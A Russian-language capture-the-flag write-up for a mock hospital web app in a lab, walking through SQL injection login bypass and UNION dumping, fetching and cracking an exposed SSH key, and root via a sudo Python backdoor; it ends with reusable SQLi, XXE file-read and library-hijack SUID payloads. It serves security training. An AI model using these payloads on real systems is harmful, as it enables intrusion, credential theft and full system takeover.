# AUESCity Hospital — Port 8002

**Platform:** NatCTF | **Category:** Web | **Difficulty:** Medium | **Date:** 2026-05-12 | **Status:** ✅

---

## Target
- **Host:** 192.168.101.25:8002
- **Стек:** Python 3.12 / Flask / SQLite

---

## Суть

> Больничная MIS с SQLi в форме логина (прямая конкатенация строк). Через UNION достаём таблицу `users` — там base64-закодированный путь к SSH-ключу. Скачиваем ключ, брутим passphrase, заходим как `doctor`. Root — через sudo Python3 + `pty.spawn("/bin/bash")` в `/opt/utils.py` (встроенный бэкдор, не нужно писать свой utils.py).

---

## Разведка

### Что нашли
- Flask-приложение, `/login` принимает POST
- SQLi в username/password — конкатенация без экранирования
- Таблица `patients` содержит скрытую запись с base64-хинтом
- Таблица `users` содержит base64 в поле `notes` → путь к SSH-ключу
- SSH-ключ доступен через `/.well-known/staff.key`

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/login` | POST | SQLi — raw string concat |
| `/search?name=` | GET | SQLi — UNION dump (альтернативный путь) |
| `/api/v2/patients/<id>` | GET | IDOR — все пациенты включая system_audit |
| `/.well-known/staff.key` | GET | SSH приватный ключ |
| `/upload-report` | POST | XXE — ограничен hospital/ и /home/doctor/ |

---

## Эксплуатация

### Шаги

**1. SQLi в логине → bypass**

```bash
# username: admin'--
# password: anything
curl -X POST http://192.168.101.25:8002/login \
  -d "username=admin'--&password=x" -c cookies.txt -L
```

**2. UNION SQLi → дамп таблицы users**

```bash
# В поле username:
' UNION SELECT 1,username,password,role,notes FROM users--
```

Результат через `/search` (нужна авторизация, используй `-b cookies.txt`):
```bash
curl -b cookies.txt 'http://192.168.101.25:8002/search?name=%27%20UNION%20SELECT%20id%2Cusername%2Cpassword%2Crole%2Cnotes%20FROM%20users--'
```

Таблица users:
| username | password | notes (base64) |
|----------|----------|----------------|
| admin | [redacted] | — |
| doctor | [redacted] | `c3NoIGtleS...` = `ssh key in /var/www/html/hospital/.well-known/staff.key` |
| nurse | nurse123 | — |

**3. Декодируем base64 → путь к ключу**

```bash
echo 'c3NoIGtleSBpbiAvdmFyL3d3dy9odG1sL2hvc3BpdGFsLy53ZWxsLWtub3duL3N0YWZmLmtleQ==' | base64 -d
# ssh key in /var/www/html/hospital/.well-known/staff.key
```

**4. Скачиваем SSH-ключ**

```bash
curl http://192.168.101.25:8002/.well-known/staff.key -o staff.key
chmod 600 staff.key
```

**5. Брутим passphrase ключа**

```bash
ssh2john staff.key > keyhash.txt
john keyhash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Passphrase: [redacted]
```

**6. SSH как doctor → user flag**

```bash
ssh -i staff.key doctor@192.168.101.25
# Passphrase: [redacted]

cat /home/doctor/hospital/records/2025/.hidden_record
# или
cat /home/doctor/user.txt
```

**7. Root через встроенный бэкдор в /opt/utils.py**

```bash
sudo -l
# doctor ALL=(root) NOPASSWD: /usr/bin/python3 /opt/hospital_report.py

# /opt/utils.py содержит: import pty; def generate_report(): pty.spawn("/bin/bash")
# Просто запускаем — получаем root shell:
cd /tmp && sudo /usr/bin/python3 /opt/hospital_report.py
# Системный utils.py запустит pty.spawn → интерактивный bash как root
cat /root/hospital_root.txt
```

> ⚠️ Требует интерактивного TTY (sudo use_pty). Через SSH с флагом `-t`:
> `ssh -t -i staff.key doctor@<IP>`

### Итоговый пейлоад
```bash
# SQLi bypass login
username=admin'--&password=x

# UNION dump users (через /search, нужна авторизация)
' UNION SELECT id,username,password,role,notes FROM users--

# Root — встроенный бэкдор
# /opt/utils.py уже делает pty.spawn("/bin/bash")
# Нужен интерактивный терминал:
cd /tmp && sudo /usr/bin/python3 /opt/hospital_report.py
# → root shell
cat /root/hospital_root.txt
```

---

## Лут

| Что | Значение |
|-----|----------|
| Admin creds | `admin:[redacted]` |
| Doctor creds | `doctor:[redacted]` |
| SSH key | `/.well-known/staff.key` (passphrase: `[redacted]`) |
| 🚩 Flag 1 (user) | `natctf{REDACTED}` |
| 🚩 Flag 2 (root) | `natctf{REDACTED}` |

---

## Вывод

> base64 в полях БД — первый инстинкт декодировать. Passphrase к SSH-ключу = пароль из БД: люди переиспользуют пароли. Library Hijack работает, если скрипт делает bare `import utils` без абсолютного пути и запускается через sudo.

---

## Пейлоады на будущее

```bash
# SQLi UNION dump (SQLite, 5 колонок)
' UNION SELECT id,username,password,role,notes FROM users--

# XXE local file read
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r><a>&x;</a></r>

# Python Library Hijack
cat > /tmp/utils.py << 'EOF'
import os
def generate_report():
    os.system('chmod +s /bin/bash')
EOF
cd /tmp && sudo python3 /opt/script.py
bash -p
```

---

## References
- `/home/doctor/hospital/records/2025/.hidden_record` — Flag 1
- `/root/hospital_root.txt` — Flag 2
- `/opt/hospital_report.py` — sudo script (imports utils)
